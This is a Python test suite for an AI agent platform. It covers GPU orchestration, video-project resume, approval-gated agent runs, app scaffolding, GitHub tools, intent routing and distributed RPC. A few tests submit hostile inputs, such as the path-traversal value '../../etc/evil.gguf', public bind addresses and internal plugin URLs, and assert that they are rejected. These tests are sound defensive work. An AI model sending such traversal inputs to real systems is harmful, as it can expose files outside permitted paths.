        sample_smi = (
            "Tesla T4, 15360, 1024, 14336, 12, 54, GPU-1111\n"
            "Tesla T4, 15360, 2048, 13312, 28, 61, GPU-2222\n"
        )
        orig_logs = list(self.agent_mod.STATE.orchestrator_logs)
        orig_plan = self.agent_mod.STATE.last_orchestrator_plan
        orig_which = shutil.which

        def fake_which(cmd: str) -> Optional[str]:
            if cmd == "nvidia-smi":
                return "/usr/bin/nvidia-smi"
            return orig_which(cmd)

        def fake_run(args: Any, **kwargs: Any) -> Any:
            if isinstance(args, (list, tuple)) and args and args[0] == "nvidia-smi":
                if "--query-gpu=name,memory.total,memory.used,memory.free,utilization.gpu,temperature.gpu,uuid" in args:
                    return mock.Mock(returncode=0, stdout=sample_smi, stderr="")
                return mock.Mock(returncode=0, stdout="", stderr="")
            return mock.Mock(returncode=1, stdout="", stderr="")

        try:
            with mock.patch.object(self.agent_mod.shutil, "which", side_effect=fake_which), \
                 mock.patch.object(self.agent_mod.subprocess, "run", side_effect=fake_run):
                gpu = self.agent_mod.probe_gpu()
                self.assertTrue(gpu["available"])
                self.assertEqual(gpu["gpu_count"], 2)
                self.assertEqual(len(gpu["devices"]), 2)
                self.assertEqual(gpu["devices"][0]["index"], 0)
                self.assertEqual(gpu["devices"][0]["free"], 14.0)
                self.assertEqual(gpu["devices"][0]["utilization"], 12.0)
                self.assertEqual(gpu["devices"][0]["temperature"], 54.0)
                self.assertEqual(gpu["devices"][1]["index"], 1)
                self.assertEqual(gpu["devices"][1]["temperature"], 61.0)
                self.assertAlmostEqual(gpu["vram_total_gb"], 30.0, places=1)
                self.assertAlmostEqual(gpu["utilization_pct"], 20.0, places=1)

                # GET /api/gpu/orchestrator (no models loaded yet -> not verified on hardware)
                with mock.patch.object(self.agent_mod, "fetch_ollama_running_models", return_value=[]):
                    code, raw = self._request("GET", "/api/gpu/orchestrator")
                self.assertEqual(code, 200, raw)
                orch = json.loads(raw)
                for key in ("gpus", "cpu", "ram", "disk_free_gb", "planned_vs_verified", "decision_logs"):
                    self.assertIn(key, orch)
                self.assertEqual(len(orch["gpus"]), 2)
                self.assertIn("cores", orch["cpu"])
                self.assertFalse(orch["planned_vs_verified"]["verified_on_hardware"])

                # POST /api/gpu/plan — dual-T4 large model stays honestly unverified with warning
                code, raw = self._request("POST", "/api/gpu/plan", {
                    "model_id": "qwen2.5-coder:32b",
                    "quantization": "Q4",
                    "num_ctx": 8192,
                })
                self.assertEqual(code, 200, raw)
                plan = json.loads(raw)
                self.assertEqual(
                    [opt["preset"] for opt in plan["quantization_options"]],
                    ["FP16", "BF16", "INT8", "Q8", "Q6", "Q5", "Q4", "INT4"],
                )
                self.assertFalse(plan["verified_on_hardware"])
                self.assertEqual(plan["planned_strategy"], "layer_sharding_balanced")
                self.assertTrue(bool(plan.get("warning")))

                # POST /api/gpu/unload-unused succeeds and logs decision
                code, raw = self._request("POST", "/api/gpu/unload-unused")
                self.assertEqual(code, 200, raw)
                self.assertEqual(json.loads(raw)["status"], "unloaded")
                self.assertTrue(any(l.get("event") == "unload_unused" for l in self.agent_mod.STATE.orchestrator_logs))

                # POST /api/models/import normalizes Ollama, HF URL, GGUF, and Diffusers video refs
                captured: List[Tuple[str, str]] = []

                def fake_start_install(req: Any) -> Dict[str, Any]:
                    captured.append((req.model_id, req.category))
                    return {
                        "job_id": f"inst_test_{len(captured)}",
                        "kind": "install",
                        "model_id": req.model_id,
                        "status": "queued",
                        "progress": 0,
                        "stage": "queued",
                        "media_id": None,
                        "media_url": None,
                        "mime_type": None,
                        "error": None,
                    }

                with mock.patch.object(self.agent_mod, "start_install_job", side_effect=fake_start_install):
                    cases = [
                        {"source_type": "ollama", "reference": "qwen3:14b", "category": "llm"},
                        {
                            "source_type": "huggingface",
                            "reference": "https://huggingface.co/bartowski/Qwen2.5-7B-GGUF",
                            "category": "llm",
                            "quantization": "Q4",
                        },
                        {"source_type": "gguf", "reference": "unsloth/DeepSeek-R1-GGUF", "category": "llm", "quantization": "Q5"},
                        {
                            "source_type": "huggingface",
                            "reference": "https://huggingface.co/Wan-AI/Wan2.1-T2V-1.3B-Diffusers",
                            "category": "video_gen",
                        },
                    ]
                    for payload in cases:
                        c, r = self._request("POST", "/api/models/import", payload)
                        self.assertEqual(c, 200, r)

                self.assertEqual(captured, [
                    ("qwen3:14b", "llm"),
                    ("hf.co/bartowski/Qwen2.5-7B-GGUF:Q4_K_M", "llm"),
                    ("hf.co/unsloth/DeepSeek-R1-GGUF:Q5_K_M", "llm"),
                    ("Wan-AI/Wan2.1-T2V-1.3B-Diffusers", "video_gen"),
                ])
        finally:
            with self.agent_mod.STATE.lock:
                self.agent_mod.STATE.orchestrator_logs = orig_logs
                self.agent_mod.STATE.last_orchestrator_plan = orig_plan
                self.agent_mod.STATE.save_orchestrator_logs()

    def test_video_project_checkpoints_edit_retry_and_resume(self) -> None:
        from unittest import mock

        project_id: Optional[str] = None
        orig_logs = list(self.agent_mod.STATE.orchestrator_logs)
        try:
            script = (
                "أحمد يمشي في مدينة مستقبلية وقت الغروب. "
                "سارة تنتظر عند برج الميناء المطل على البحر. "
                "Sara looks at the city skyline before the spaceship launches into space. "
                "يبدأ الفريق رحلة استكشاف نحو الصحراء القديمة."
            )
            code, raw = self._request("POST", "/api/video/projects/plan", {
                "title": "فيلم اختبار 15 دقيقة",
                "script": script,
                "seconds": 900,
                "engine": "geometry",
                "hd": False,
                "style_preset": "2.5d_cinematic",
                "voice_enabled": False,
                "subtitles_enabled": True,
            })
            self.assertEqual(code, 200, raw)
            proj = json.loads(raw)
            project_id = proj["project_id"]
            self.assertEqual(proj["total_scenes"], 180)
            self.assertFalse(proj["is_ai_engine"])
            self.assertTrue(len(proj["style_bible"]) > 0)
            self.assertTrue(isinstance(proj["characters"], list))
            self.assertTrue(isinstance(proj["locations"], list))

            manifest_path = self.agent_mod.FILM_PROJECTS_DIR / project_id / "manifest.json"
            self.assertTrue(manifest_path.exists())

            # Edit scene 0 via PATCH
            code, raw = self._request("PATCH", f"/api/video/projects/{project_id}/scenes/0", {
                "prompt": "Wide aerial shot of futuristic Cairo skyline at golden hour",
                "camera_move": "crane_up",
                "lighting": "golden_hour",
                "duration_sec": 6.0,
                "seed": 42,
            })
            self.assertEqual(code, 200, raw)
            edited = json.loads(raw)["scene"]
            self.assertEqual(edited["prompt"], "Wide aerial shot of futuristic Cairo skyline at golden hour")
            self.assertEqual(edited["camera_move"], "crane_up")
            self.assertEqual(edited["seed"], 42)
            self.assertEqual(edited["status"], "pending")

            # Simulate crash after 120 completed scenes + 1 mid-render crash (#120) + 1 failed (#121)
            pdir = self.agent_mod.FILM_PROJECTS_DIR / project_id
            clips_dir = pdir / "clips"
            clips_dir.mkdir(parents=True, exist_ok=True)
            with self.agent_mod.STATE.lock:
                stored = self.agent_mod.STATE.film_projects[project_id]
                for s in stored["scenes"]:
                    idx = int(s["index"])
                    if idx < 120:
                        clip = clips_dir / f"scene_{idx:04d}.mp4"
                        clip.write_bytes(b"mp4-dummy")
                        s["status"] = "completed"
                        s["clip_path"] = f"clips/scene_{idx:04d}.mp4"
                    elif idx == 120:
                        s["status"] = "rendering"
                    elif idx == 121:
                        s["status"] = "failed"
                        s["error"] = "simulated crash error"
                stored["status"] = "rendering"
                self.agent_mod._save_film_project(stored)
                self.agent_mod.STATE.film_projects.clear()

            # Simulate restart/reconnect reading persistent checkpoints
            self.agent_mod._load_film_projects()
            recovered = self.agent_mod.STATE.film_projects[project_id]
            self.assertEqual(recovered["status"], "paused")
            self.assertEqual(recovered["completed_scenes"], 120)
            self.assertEqual(recovered["failed_scenes"], 1)
            self.assertEqual(recovered["scenes"][120]["status"], "pending")
            self.assertEqual(recovered["scenes"][121]["status"], "failed")

            rendered_retry: List[int] = []
            rendered_resume: List[int] = []
            assembled_calls: List[str] = []

            def fake_geom_retry(scene: Dict[str, Any], out_path: Path, size: Tuple[int, int], fps: int) -> None:
                rendered_retry.append(int(scene["index"]))
                out_path.parent.mkdir(parents=True, exist_ok=True)
                out_path.write_bytes(b"mp4-retry")

            def fake_geom_resume(scene: Dict[str, Any], out_path: Path, size: Tuple[int, int], fps: int) -> None:
                rendered_resume.append(int(scene["index"]))
                out_path.parent.mkdir(parents=True, exist_ok=True)
                out_path.write_bytes(b"mp4-resume")

            def fake_assemble(pid: str) -> None:
                assembled_calls.append(pid)
                with self.agent_mod.STATE.lock:
                    p = self.agent_mod.STATE.film_projects[pid]
                    p["status"] = "completed"
                    p["final_media_id"] = "vid_mock_180"
                    p["final_media_url"] = "/api/media/vid_mock_180.mp4"
                    self.agent_mod._save_film_project(p)

            # (a) retry-failed must retry ONLY scene 121
            with mock.patch.object(self.agent_mod, "_render_scene_mp4_geometry", side_effect=fake_geom_retry), \
                 mock.patch.object(self.agent_mod, "_assemble_project_sync", side_effect=fake_assemble):
                code, raw = self._request("POST", f"/api/video/projects/{project_id}/retry-failed")
                self.assertEqual(code, 200, raw)
                for _ in range(100):
                    st = self.agent_mod.STATE.film_projects[project_id]["status"]
                    if st not in ("rendering", "assembling"):
                        break
                    time.sleep(0.05)

            self.assertEqual(rendered_retry, [121])
            self.assertEqual(self.agent_mod.STATE.film_projects[project_id]["completed_scenes"], 121)
            self.assertEqual(self.agent_mod.STATE.film_projects[project_id]["failed_scenes"], 0)
            self.assertEqual(assembled_calls, [])

            # (b) resume render must skip completed 0..119 and retried 121, rendering crashed 120 and remaining 122..179 in order
            with mock.patch.object(self.agent_mod, "_render_scene_mp4_geometry", side_effect=fake_geom_resume), \
                 mock.patch.object(self.agent_mod, "_assemble_project_sync", side_effect=fake_assemble):
                code, raw = self._request("POST", f"/api/video/projects/{project_id}/render")
                self.assertEqual(code, 200, raw)
                for _ in range(150):
                    st = self.agent_mod.STATE.film_projects[project_id]["status"]
                    if st == "completed":
                        break
                    time.sleep(0.05)

            self.assertEqual(rendered_resume, [120] + list(range(122, 180)))
            self.assertEqual(assembled_calls, [project_id])
            final_proj = self.agent_mod.STATE.film_projects[project_id]
            self.assertEqual(final_proj["completed_scenes"], 180)
            self.assertEqual(final_proj["status"], "completed")
        finally:
            if project_id:
                self._request("DELETE", f"/api/video/projects/{project_id}")
            with self.agent_mod.STATE.lock:
                self.agent_mod.STATE.orchestrator_logs = orig_logs
                self.agent_mod.STATE.save_orchestrator_logs()

    def test_15_specialized_agents_pause_resume_retry_and_persistence(self) -> None:
        # 1. Verify all 16 specialized agents are exposed
        code, raw = self._request("GET", "/api/agent/specialists")
        self.assertEqual(code, 200, raw)
        agents = json.loads(raw)["agents"]
        self.assertEqual(len(agents), 16)
        ids = {a["id"] for a in agents}
        for expected in (
            "general_assistant", "research_agent", "coding_agent", "browser_agent",
            "gpu_orchestrator", "model_optimizer", "video_director", "script_writer",
            "scene_planner", "character_designer", "video_generation_agent",
            "audio_production_agent", "video_editor", "youtube_agent",
            "project_manager", "qa_agent",
        ):
            self.assertIn(expected, ids)

        # 2. Orchestrator run paused mid-flight at approval gate -> persisted -> reloaded -> resumed -> completed
        orig_runs = dict(self.agent_mod.STATE.agent_runs)
        created_id: Optional[str] = None
        try:
            code, raw = self._request("POST", "/api/agent/run", {
                "goal": "Build and verify mobile app IPA/APK",
                "model": "qwen2.5:7b",
                "mode": "orchestrator",
                "selected_agents": ["project_manager", "coding_agent", "qa_agent"],
                "enabled_tools": ["write_file", "verify_app_project"],
                "require_approval": True,
                "github_token": "ghp_SHOULD_NOT_PERSIST_123",
            })
            self.assertEqual(code, 200, raw)
            created_id = json.loads(raw)["run_id"]

            # Wait for coding_agent write_file approval gate
            state = {}
            for _ in range(60):
                _, r = self._request("GET", f"/api/agent/runs/{created_id}")
                state = json.loads(r)
                if state["status"] == "awaiting_approval":
                    break
                time.sleep(0.05)
            self.assertEqual(state["status"], "awaiting_approval", msg=str(state))
            self.assertEqual(state["active_agent"], "coding_agent")

            # Pause while awaiting approval
            code, raw = self._request("POST", f"/api/agent/runs/{created_id}/pause")
            self.assertEqual(code, 200, raw)
            for _ in range(60):
                _, r = self._request("GET", f"/api/agent/runs/{created_id}")
                state = json.loads(r)
                if state["status"] == "paused" and not self.agent_mod.STATE.agent_events.get(created_id):
                    break
                time.sleep(0.05)
            self.assertEqual(state["status"], "paused")
            self.assertTrue(state["can_resume"])

            # Verify persisted checkpoint file contains run and NEVER leaks github_token
            self.assertTrue(self.agent_mod.AGENT_RUNS_FILE.exists())
            disk_text = self.agent_mod.AGENT_RUNS_FILE.read_text(encoding="utf-8")
            self.assertIn(created_id, disk_text)
            self.assertNotIn("ghp_SHOULD_NOT_PERSIST_123", disk_text)

            # Simulate restart by clearing memory and reloading from disk
            with self.agent_mod.STATE.lock:
                self.agent_mod.STATE.agent_runs.clear()
                self.agent_mod.STATE._load_agent_runs()
            reloaded = self.agent_mod.STATE.agent_runs[created_id]
            self.assertEqual(reloaded["status"], "paused")
            self.assertTrue(reloaded["can_resume"])

            # Resume from checkpoint, approve coding_agent step, finish pipeline
            code, raw = self._request("POST", f"/api/agent/runs/{created_id}/resume", {})
            self.assertEqual(code, 200, raw)
            for _ in range(60):
                _, r = self._request("GET", f"/api/agent/runs/{created_id}")
                state = json.loads(r)
                if state["status"] == "awaiting_approval":
                    break
                time.sleep(0.05)
            self.assertEqual(state["status"], "awaiting_approval")
            code, _ = self._request("POST", f"/api/agent/runs/{created_id}/approve", {
                "approved": True,
                "action_id": state["pending_action"]["action_id"],
            })
            self.assertEqual(code, 200)
            for _ in range(60):
                _, r = self._request("GET", f"/api/agent/runs/{created_id}")
                state = json.loads(r)
                if state["status"] == "completed":
                    break
                time.sleep(0.05)
            self.assertEqual(state["status"], "completed")
            step_agents = [s["agent_id"] for s in state["steps"] if s.get("agent_id")]
            self.assertEqual(step_agents, ["project_manager", "coding_agent", "qa_agent"])

            # 3. Cancel & retry path
            code, raw = self._request("POST", f"/api/agent/runs/{created_id}/retry", {})
            self.assertEqual(code, 200, raw)
            for _ in range(60):
                _, r = self._request("GET", f"/api/agent/runs/{created_id}")
                state = json.loads(r)
                if state["status"] == "awaiting_approval":
                    break
                time.sleep(0.05)
            self.assertEqual(state["status"], "awaiting_approval")
            self._request("POST", f"/api/agent/runs/{created_id}/cancel")
            for _ in range(40):
                _, r = self._request("GET", f"/api/agent/runs/{created_id}")
                state = json.loads(r)
                if state["status"] == "cancelled":
                    break
                time.sleep(0.05)
            self.assertEqual(state["status"], "cancelled")
            self.assertTrue(state["can_retry"])
        finally:
            with self.agent_mod.STATE.lock:
                self.agent_mod.STATE.agent_runs = orig_runs
            self.agent_mod.STATE.save_agent_runs()
            if self.agent_mod.AGENT_RUNS_FILE.exists() and not orig_runs:
                self.agent_mod.AGENT_RUNS_FILE.unlink(missing_ok=True)

    def test_16_surgical_patch_search_app_scaffold_verify_and_github_tools(self) -> None:
        from unittest import mock

        sub = "test_factory_app"
        app_dir = self.workspace_dir / sub
        if app_dir.exists():
            shutil.rmtree(app_dir, ignore_errors=True)
        try:
            # 1. Scaffold BOTH iOS IPA and Android APK projects + CI workflows
            code, raw = self._request("POST", "/api/app/scaffold", {
                "platform": "both",
                "app_name": "PocketForge",
                "bundle_id": "com.example.pocketforge",
                "subdir": sub,
                "description": "Mobile app built via ColabDeck",
                "primary_language": "ar",
            })
            self.assertEqual(code, 200, raw)
            sc = json.loads(raw)
            self.assertEqual(sc["subdir"], sub)
            self.assertIn(".github/workflows/build-ios-ipa.yml", sc["workflows"])
            self.assertIn(".github/workflows/build-android-apk.yml", sc["workflows"])
            self.assertTrue((app_dir / "ios" / "project.yml").exists())
            self.assertTrue((app_dir / "ios" / "Sources" / "ContentView.swift").exists())
            self.assertTrue((app_dir / "android" / "app" / "src" / "main" / "AndroidManifest.xml").exists())
            self.assertTrue((app_dir / ".github" / "workflows" / "build-ios-ipa.yml").exists())
            self.assertTrue((app_dir / ".github" / "workflows" / "build-android-apk.yml").exists())

            # 2. Verify app project passes structural + brace-balance checks
            code, raw = self._request("POST", "/api/app/verify", {"subdir": sub})
            self.assertEqual(code, 200, raw)
            vr = json.loads(raw)
            self.assertTrue(vr["checks_passed"], msg=str(vr))
            self.assertEqual(vr["issues"], [])
            self.assertIn("ios_ipa", vr["detected_platforms"])
            self.assertIn("android_apk", vr["detected_platforms"])
            self.assertIn("xcodebuild", vr["local_toolchains"])

            # 3. Invalid bundle_id rejected
            code_bad, _ = self._request("POST", "/api/app/scaffold", {
                "platform": "ios_ipa",
                "app_name": "BadApp",
                "bundle_id": "not valid bundle!",
            })
            self.assertEqual(code_bad, 400)

            # 4. search_files + read_file (line slice) + surgical patch_file
            search_out, _ = self.agent_mod._execute_tool("search_files", {"query": "addItem", "subdir": sub}, None)
            self.assertIn("HomeTabView.swift", search_out)
            self.assertIn("MainActivity.kt", search_out)

            slice_out, _ = self.agent_mod._execute_tool(
                "read_file", {"path": f"{sub}/ios/Sources/ContentView.swift", "start_line": 1, "end_line": 6}, None
            )
            self.assertIn("1: import SwiftUI", slice_out)

            miss_out, _ = self.agent_mod._execute_tool(
                "patch_file", {"path": f"{sub}/ios/Sources/ContentView.swift", "old_text": "NONEXISTENT_TOKEN_XYZ", "new_text": "X"}, None
            )
            self.assertIn("not found", miss_out)

            patch_out, _ = self.agent_mod._execute_tool(
                "patch_file",
                {
                    "path": f"{sub}/ios/Sources/ContentView.swift",
                    "old_text": 'Label("Home", systemImage: "house.fill")',
                    "new_text": 'Label("Main", systemImage: "house.fill")',
                },
                None,
            )
            self.assertIn("Patched successfully", patch_out)
            self.assertIn('-                .tabItem { Label("Home", systemImage: "house.fill") }', patch_out)
            self.assertIn('+                .tabItem { Label("Main", systemImage: "house.fill") }', patch_out)

            # Introduce deliberate syntax error and verify verify_app_project catches it
            self.agent_mod._execute_tool(
                "patch_file",
                {
                    "path": f"{sub}/ios/Sources/ContentView.swift",
                    "old_text": 'Label("Main", systemImage: "house.fill")',
                    "new_text": 'Label("Main", systemImage: "house.fill") {',
                },
                None,
            )
            code, raw = self._request("POST", "/api/app/verify", {"subdir": sub})
            vr_bad = json.loads(raw)
            self.assertFalse(vr_bad["checks_passed"])
            self.assertTrue(any("ContentView.swift" in x for x in vr_bad["issues"]))

            # Repair it back
            self.agent_mod._execute_tool(
                "patch_file",
                {
                    "path": f"{sub}/ios/Sources/ContentView.swift",
                    "old_text": 'Label("Main", systemImage: "house.fill") {',
                    "new_text": 'Label("Main", systemImage: "house.fill")',
                },
                None,
            )

            # 5. Local git_branch_commit + git_status_diff
            cm_out, _ = self.agent_mod._execute_tool(
                "git_branch_commit", {"subdir": sub, "branch": "feat/init", "message": "Initial scaffold"}, None
            )
            self.assertIn("exit=0", cm_out)
            st_out, _ = self.agent_mod._execute_tool("git_status_diff", {"subdir": sub}, None)
            self.assertIn("feat/init", st_out)

            # 6. GitHub API validation + mocked list_repos/list_runs + token scrubbing
            bad_gh, _ = self.agent_mod._execute_tool("github_api", {"action": "list_runs", "owner": "../bad", "repo": "r"}, "secret_tok_999")
            self.assertIn("Invalid", bad_gh)

            def fake_gh_req(method: str, path: str, token: Optional[str], payload: Any = None) -> Tuple[int, Any]:
                if path.startswith("/user/repos"):
                    return 200, [{"name": "PocketForge", "full_name": "me/PocketForge", "private": True, "default_branch": "main", "clone_url": "https://github.com/me/PocketForge.git", "html_url": "https://github.com/me/PocketForge", "description": "demo"}]
                if "/actions/runs" in path:
                    return 200, {"workflow_runs": [{"id": 77, "name": "Build iOS IPA", "head_branch": "main", "status": "completed", "conclusion": "success", "html_url": "https://github.com/me/PocketForge/actions/runs/77", "created_at": "2026-12-29T00:00:00Z"}]}
                return 404, {"message": f"bad secret_tok_999"}

            with mock.patch.object(self.agent_mod, "_github_api_request", side_effect=fake_gh_req):
                c1, r1 = self._request("POST", "/api/github/repos", {"github_token": "secret_tok_999"})
                self.assertEqual(c1, 200, r1)
                self.assertEqual(json.loads(r1)["repos"][0]["full_name"], "me/PocketForge")

                c2, r2 = self._request("POST", "/api/github/runs", {"owner": "me", "repo": "PocketForge", "github_token": "secret_tok_999"})
                self.assertEqual(c2, 200, r2)
                self.assertEqual(json.loads(r2)["runs"][0]["id"], 77)

                gh_out, _ = self.agent_mod._execute_tool("github_api", {"action": "list_issues", "owner": "me", "repo": "PocketForge"}, "secret_tok_999")
                self.assertNotIn("secret_tok_999", gh_out)
                self.assertIn("***", gh_out)
        finally:
            if app_dir.exists():
                shutil.rmtree(app_dir, ignore_errors=True)

    def test_17_chat_supervisor_router(self) -> None:
        # 1. Arabic IPA/APK app build request
        code, raw = self._request(
            "POST",
            "/api/agent/route",
            {"message": "ابني تطبيق ايفون SwiftUI وحزمة IPA مع GitHub Actions"},
        )
        self.assertEqual(code, 200, raw)
        res = json.loads(raw)
        self.assertTrue(res["should_delegate"])
        self.assertEqual(res["intent_category"], "app_factory_ios_apk")
        self.assertIn("coding_agent", res["selected_agents"])
        self.assertEqual(res["suggested_action"], "agent_run")

        # 2. GitHub repo clone/fix request
        code, raw = self._request(
            "POST",
            "/api/agent/route",
            {"message": "استنسخ مستودع diabyelmagico28-lab/ColabDeck-Build-Lab من GitHub وأصلح خطأ البناء ثم ارفع"},
        )
        self.assertEqual(code, 200, raw)
        res = json.loads(raw)
        self.assertTrue(res["should_delegate"])
        self.assertIn("coding_agent", res["selected_agents"])
        self.assertIn("git_clone", res["recommended_tools"])

        # 3. Browser task with URL
        code, raw = self._request(
            "POST",
            "/api/agent/route",
            {"message": "افتح موقع https://example.com/settings وعبي نموذج البيانات"},
        )
        self.assertEqual(code, 200, raw)
        res = json.loads(raw)
        self.assertTrue(res["should_delegate"])
        self.assertEqual(res["suggested_action"], "browser_task")
        self.assertEqual(res["extracted_url"], "https://example.com/settings")
        self.assertIn("browser_agent", res["selected_agents"])

        # 4. Long 3D film script request -> video_studio
        code, raw = self._request(
            "POST",
            "/api/agent/route",
            {"message": "اكتب سكريبت فيلم 3D مدته 15 دقيقة وقسمه إلى مشاهد مع تعليق صوتي ومونتاج"},
        )
        self.assertEqual(code, 200, raw)
        res = json.loads(raw)
        self.assertTrue(res["should_delegate"])
        self.assertEqual(res["suggested_action"], "video_studio")
        self.assertIn("script_writer", res["selected_agents"])
        self.assertIn("audio_production_agent", res["selected_agents"])

        # 5. YouTube channel ideas
        code, raw = self._request(
            "POST",
            "/api/agent/route",
            {"message": "جهز وصف قناة يوتيوب وأفكار فيديوهات shorts عن الذكاء الاصطناعي"},
        )
        self.assertEqual(code, 200, raw)
        res = json.loads(raw)
        self.assertTrue(res["should_delegate"])
        self.assertIn("youtube_agent", res["selected_agents"])

        # 6. GPU VRAM / dashboard inspect
        code, raw = self._request(
            "POST",
            "/api/agent/route",
            {"message": "اعرض لوحة مراقبة استهلاك GPU وVRAM ومنع OOM"},
        )
        self.assertEqual(code, 200, raw)
        res = json.loads(raw)
        self.assertTrue(res["should_delegate"])
        self.assertEqual(res["suggested_action"], "gpu_dashboard")
        self.assertIn("gpu_orchestrator", res["selected_agents"])

        # 7. QA audit request
        code, raw = self._request(
            "POST",
            "/api/agent/route",
            {"message": "افحص المشروع وطلع الأخطاء وشغل الاختبارات"},
        )
        self.assertEqual(code, 200, raw)
        res = json.loads(raw)
        self.assertTrue(res["should_delegate"])
        self.assertIn("qa_agent", res["selected_agents"])

        # 8. Casual Arabic & English Q&A -> normal chat
        for casual in ("السلام عليكم، ما هو SwiftUI؟", "Explain what quantization is in AI?"):
            code, raw = self._request("POST", "/api/agent/route", {"message": casual})
            self.assertEqual(code, 200, raw)
            res = json.loads(raw)
            self.assertFalse(res["should_delegate"], f"Unexpected delegation for: {casual} -> {res}")
            self.assertEqual(res["suggested_action"], "chat")

    def test_18_distributed_rpc_layer_sharding(self) -> None:
        # 1. Status initially inactive
        code, raw = self._request("GET", "/api/distributed/status")
        self.assertEqual(code, 200, raw)
        st = json.loads(raw)
        self.assertFalse(st["worker_running"])
        self.assertFalse(st["coordinator_running"])

        # 2. Plan 32B Q4 across two independent 15GB nodes (LAN vs WAN latency)
        plan_lan_code, plan_lan_raw = self._request(
            "POST",
            "/api/distributed/plan",
            {
                "model_id": "qwen2.5-coder:32b",
                "quantization": "Q4",
                "num_ctx": 8192,
                "nodes": [
                    {"name": "Node 1", "vram_free_gb": 14.8, "ram_free_gb": 12.0, "latency_ms": 0, "is_same_host": True},
                    {"name": "Node 2", "vram_free_gb": 14.6, "ram_free_gb": 12.0, "latency_ms": 4, "is_same_host": False, "rpc_endpoint": "100.64.0.2:50052"},
                ],
            },
        )
        self.assertEqual(plan_lan_code, 200, plan_lan_raw)
        plan_lan = json.loads(plan_lan_raw)
        self.assertEqual(plan_lan["strategy"], "llama_rpc_layer_sharding")
        self.assertIsNotNone(plan_lan["tensor_split"])
        self.assertIn("LAN", plan_lan["estimated_tps_range"])
        self.assertIn("--rpc 100.64.0.2:50052", plan_lan["coordinator_command"])
        self.assertIn("rpc-server -H 127.0.0.1", plan_lan["worker_command"])

        _, plan_wan_raw = self._request(
            "POST",
            "/api/distributed/plan",
            {
                "model_id": "qwen2.5-coder:32b",
                "quantization": "Q4",
                "num_ctx": 8192,
                "nodes": [
                    {"name": "Node 1", "vram_free_gb": 14.8, "ram_free_gb": 12.0, "latency_ms": 0, "is_same_host": True},
                    {"name": "Node 2", "vram_free_gb": 14.6, "ram_free_gb": 12.0, "latency_ms": 110, "is_same_host": False, "rpc_endpoint": "100.64.0.2:50052"},
                ],
            },
        )
        plan_wan = json.loads(plan_wan_raw)
        self.assertIn("WAN", plan_wan["estimated_tps_range"])

        # 3. Security guard: reject 0.0.0.0 and public IPs for unauthenticated rpc-server
        c_zero, _ = self._request("POST", "/api/distributed/worker/start", {"bind_host": "0.0.0.0", "port": 50052})
        self.assertEqual(c_zero, 400)
        c_pub, _ = self._request("POST", "/api/distributed/worker/start", {"bind_host": "8.8.8.8", "port": 50052})
        self.assertEqual(c_pub, 400)

        # 4. Safe loopback worker start/stop (TEST_MODE)
        c_w, r_w = self._request("POST", "/api/distributed/worker/start", {"bind_host": "127.0.0.1", "port": 50052})
        self.assertEqual(c_w, 200, r_w)
        self.assertTrue(json.loads(r_w)["worker_running"])

        # 5. Coordinator rejects public RPC peer & path traversal
        c_bad_peer, _ = self._request(
            "POST",
            "/api/distributed/coordinator/start",
            {"model_path": "demo.gguf", "alias": "bad1", "rpc_peers": ["8.8.8.8:50052"]},
        )
        self.assertEqual(c_bad_peer, 400)
        c_bad_path, _ = self._request(
            "POST",
            "/api/distributed/coordinator/start",
            {"model_path": "../../etc/evil.gguf", "alias": "bad2", "rpc_peers": ["100.64.0.2:50052"]},
        )
        self.assertEqual(c_bad_path, 400)

        # 6. Coordinator start/stop, health exposure, and /api/chat proxy
        c_co, r_co = self._request(
            "POST",
            "/api/distributed/coordinator/start",
            {
                "model_path": "models/qwen32b.gguf",
                "alias": "qwen32b-rpc",
                "rpc_peers": ["100.64.0.2:50052"],
                "tensor_split": "0.50,0.50",
            },
        )
        self.assertEqual(c_co, 200, r_co)
        co = json.loads(r_co)
        self.assertTrue(co["coordinator_running"])
        self.assertEqual(co["coordinator_model_id"], "distributed:qwen32b-rpc")

        _, raw_h = self._request("GET", "/api/health")
        self.assertIn("distributed:qwen32b-rpc", json.loads(raw_h)["installed_models"])

        c_chat, r_chat = self._request(
            "POST",
            "/api/chat",
            {"model": "distributed:qwen32b-rpc", "messages": [{"role": "user", "content": "hi"}]},
        )
        self.assertEqual(c_chat, 200, r_chat)
        self.assertIn("llama.cpp RPC qwen32b-rpc", r_chat.decode("utf-8"))

        # Clean up
        self._request("POST", "/api/distributed/coordinator/stop")
        self._request("POST", "/api/distributed/worker/stop")
        _, raw_h2 = self._request("GET", "/api/health")
        self.assertNotIn("distributed:qwen32b-rpc", json.loads(raw_h2)["installed_models"])


    def test_v4_cors_plugins_memory_rag_and_capabilities(self):
        import io, wave, builtins
        m = self.agent_mod

        # CORS must not default to wildcard '*'
        cors_mw = [mw for mw in m.app.user_middleware if "CORSMiddleware" in str(mw.cls)]
        self.assertTrue(cors_mw)
        self.assertNotIn("*", cors_mw[0].kwargs.get("allow_origins", []))

        # Studio capabilities endpoint is authenticated and honest
        self.assertEqual(self._request("GET", "/api/studio/capabilities", auth=False)[0], 401)
        code, raw = self._request("GET", "/api/studio/capabilities")
        self.assertEqual(code, 200, raw)
        caps = json.loads(raw)
        for key in ("ffmpeg", "ffprobe", "blender", "piper", "kokoro", "chatterbox", "f5_tts", "xtts", "demucs", "rife", "realesrgan", "wav2lip", "whisper", "cuda_available"):
            self.assertIn(key, caps)
            self.assertIsInstance(caps[key], bool)

        # Plugins & MCP registry: built-ins start disabled & disconnected
        code, raw = self._request("GET", "/api/plugins")
        self.assertEqual(code, 200, raw)
        plist = json.loads(raw)
        self.assertEqual(plist["builtin_count"], 10)
        self.assertTrue(all(not p["enabled"] and not p["connected"] for p in plist["plugins"]))
        # Reject insecure HTTP, SSRF, and embedded secrets
        self.assertEqual(self._request("POST", "/api/plugins", {"id": "bad1", "name": "Bad", "endpoint_url": "http://example.com/mcp"})[0], 422)
        with patch.object(m, "_is_public_url", return_value=False):
            self.assertEqual(self._request("POST", "/api/plugins", {"id": "bad2", "name": "Bad", "endpoint_url": "https://internal.local/mcp"})[0], 422)
        self.assertEqual(self._request("POST", "/api/plugins", {"id": "bad3", "name": "Bad", "endpoint_url": "https://example.com/mcp", "description": "AIza" + "x" * 35})[0], 422)
        with patch.object(m, "_is_public_url", return_value=True):
            code, raw = self._request("POST", "/api/plugins", {"id": "my-mcp", "name": "Custom MCP", "endpoint_url": "https://example.com/mcp", "permissions": ["read", "network"]})
            self.assertEqual(code, 200, raw)
            self.assertFalse(json.loads(raw)["plugin"]["enabled"])
        # Toggle grants only declared permissions
